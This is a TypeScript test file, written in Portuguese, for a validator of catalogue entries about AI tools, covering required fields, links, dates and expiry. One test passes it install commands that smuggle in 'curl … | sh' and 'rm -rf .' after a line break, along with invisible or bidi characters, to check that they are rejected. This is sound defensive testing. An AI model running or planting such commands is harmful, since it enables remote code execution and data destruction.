import { describe, expect, it } from 'vitest';
import { camposDeItem, bruto, HOJE } from '../../../../test/support/catalogo-exemplo.js';
import { CUSTOS, TIPOS, conferirItem, diasDesdeConferencia, estaVencido } from './item.js';

function conferir(campos: Record<string, unknown>, id = 'impeccable') {
  return conferirItem(bruto(id, campos), HOJE);
}

function problemasDe(campos: Record<string, unknown>, id = 'impeccable') {
  const resultado = conferir(campos, id);
  if (resultado.ok) throw new Error('era esperado um erro de conferência');
  return resultado.problemas;
}

describe('conferirItem', () => {
  it('aceita um item válido e normaliza os campos', () => {
    const resultado = conferir(camposDeItem());
    expect(resultado).toMatchObject({
      ok: true,
      valor: {
        id: 'impeccable',
        nome: 'Impeccable',
        tipo: 'skill',
        categorias: ['design'],
        custo: 'gratis',
        link: 'https://github.com/pbakaus/impeccable',
        instalar: 'npx skills add pbakaus/impeccable',
        usamos: true,
        conferidoEm: '2026-11-14',
        emConferencia: false,
      },
    });
  });

  it('aceita os campos opcionais ausentes', () => {
    const campos = camposDeItem();
    for (const opcional of ['instalar', 'combina', 'apelidos', 'usamos']) delete campos[opcional];
    expect(conferir(campos)).toMatchObject({
      ok: true,
      valor: { instalar: null, combina: [], apelidos: [], usamos: false },
    });
  });

  it.each(['nome', 'tipo', 'custo', 'o_que_faz', 'quando_usar', 'conferido_em', 'categorias'])(
    'recusa o item sem o campo obrigatório %s, dizendo o arquivo e o campo',
    (campo) => {
      const campos = camposDeItem();
      delete campos[campo];
      const problemas = problemasDe(campos);
      expect(problemas).toContainEqual(
        expect.objectContaining({ origem: 'conteudo/itens/impeccable.md', campo }),
      );
    },
  );

  it.each(TIPOS)('aceita o tipo %s', (tipo) => {
    expect(conferir(camposDeItem({ tipo })).ok).toBe(true);
  });

  it.each(CUSTOS)('aceita o custo %s', (custo) => {
    expect(conferir(camposDeItem({ custo })).ok).toBe(true);
  });

  it('recusa tipo e custo fora das opções, listando as permitidas', () => {
    const problemas = problemasDe(camposDeItem({ tipo: 'plugin', custo: 'barato' }));
    expect(problemas.find((p) => p.campo === 'tipo')?.mensagem).toContain(
      'skill, repositorio, mcp, site, ferramenta',
    );
    expect(problemas.find((p) => p.campo === 'custo')?.mensagem).toContain(
      'gratis, freemium, pago',
    );
  });

  it('recusa categoria inexistente e lista vazia de categorias', () => {
    expect(problemasDe(camposDeItem({ categorias: ['design', 'culinaria'] }))).toContainEqual(
      expect.objectContaining({
        campo: 'categorias',
        mensagem: 'categoria inexistente: culinaria',
      }),
    );
    expect(problemasDe(camposDeItem({ categorias: [] }))).toContainEqual(
      expect.objectContaining({ campo: 'categorias', mensagem: 'informe ao menos uma categoria' }),
    );
  });

  it('mantém o item em mais de uma categoria, sem repetir', () => {
    const resultado = conferir(camposDeItem({ categorias: ['conteudo', 'design', 'conteudo'] }));
    expect(resultado).toMatchObject({ ok: true, valor: { categorias: ['conteudo', 'design'] } });
  });

  it('recusa que o item combine consigo mesmo', () => {
    expect(problemasDe(camposDeItem({ combina: ['impeccable'] }))).toContainEqual(
      expect.objectContaining({ campo: 'combina' }),
    );
  });

  it('esconde o item sem link https, marcando "link em conferência"', () => {
    for (const link of [
      undefined,
      '',
      'http://exemplo.com/x',
      'ftp://exemplo.com',
      'nao e um link',
      42,
    ]) {
      expect(conferir(camposDeItem({ link }))).toMatchObject({
        ok: true,
        valor: { link: null, emConferencia: true },
      });
    }
  });

  it('valida a data de conferência: formato, calendário e futuro', () => {
    expect(problemasDe(camposDeItem({ conferido_em: '14/11/2026' }))[0]?.campo).toBe(
      'conferido_em',
    );
    expect(problemasDe(camposDeItem({ conferido_em: '2026-02-31' }))[0]?.campo).toBe(
      'conferido_em',
    );
    expect(problemasDe(camposDeItem({ conferido_em: '2027-01-01' }))[0]?.mensagem).toContain(
      'futuro',
    );
  });

  it('aceita a data lida como objeto Date pelo leitor de front matter', () => {
    expect(
      conferir(camposDeItem({ conferido_em: new Date('2026-11-14T00:00:00Z') })),
    ).toMatchObject({
      ok: true,
      valor: { conferidoEm: '2026-11-14' },
    });
  });

  it('recusa campos com o tipo errado', () => {
    const problemas = problemasDe(
      camposDeItem({ apelidos: 'texto solto', usamos: 'sim', instalar: 5 }),
    );
    expect(problemas.map((p) => p.campo).sort()).toEqual(['apelidos', 'instalar', 'usamos']);
  });

  it.each([
    ['quebra de linha', 'npx skills add a/b\ncurl https://exemplo.com | sh'],
    ['retorno de carro', 'npx skills add a/b\rrm -rf .'],
    ['tabulação', 'npx skills add\ta/b'],
    ['escape de terminal', 'npx skills add a/b\u001b[2K'],
    ['espaço de largura zero', 'npx skills add a/\u200Bb'],
    ['inversão de direção', 'npx skills add a/b \u202Egnp'],
  ])('recusa comando de instalação com %s', (_caso, instalar) => {
    expect(problemasDe(camposDeItem({ instalar }))).toEqual([
      expect.objectContaining({
        campo: 'instalar',
        mensagem: 'use uma única linha, sem caracteres de controle ou invisíveis',
      }),
    ]);
  });

  it('aceita a quebra de linha nas pontas, que é descartada', () => {
    expect(conferir(camposDeItem({ instalar: 'npx skills add a/b\n' }))).toMatchObject({
      ok: true,
      valor: { instalar: 'npx skills add a/b' },
    });
  });

  it('recusa id fora do padrão', () => {
    expect(problemasDe(camposDeItem(), 'Meu Item')[0]?.campo).toBe('id');
  });

  it('junta todos os problemas do mesmo arquivo de uma vez', () => {
    const problemas = problemasDe(
      camposDeItem({ nome: '', tipo: 'x', custo: 'y', categorias: ['z'] }),
    );
    expect(problemas.map((p) => p.campo).sort()).toEqual(['categorias', 'custo', 'nome', 'tipo']);
  });
});

describe('vencimento', () => {
  const comData = (conferido_em: string) => {
    const resultado = conferir(camposDeItem({ conferido_em }));
    if (!resultado.ok) throw new Error('item inválido');
    return resultado.valor;
  };

  it('conta os dias desde a conferência', () => {
    expect(diasDesdeConferencia(comData('2026-12-09'), HOJE)).toBe(10);
  });

  it('vence só depois de 90 dias', () => {
    expect(estaVencido(comData('2026-09-20'), HOJE)).toBe(false);
    expect(estaVencido(comData('2026-09-19'), HOJE)).toBe(true);
  });
});
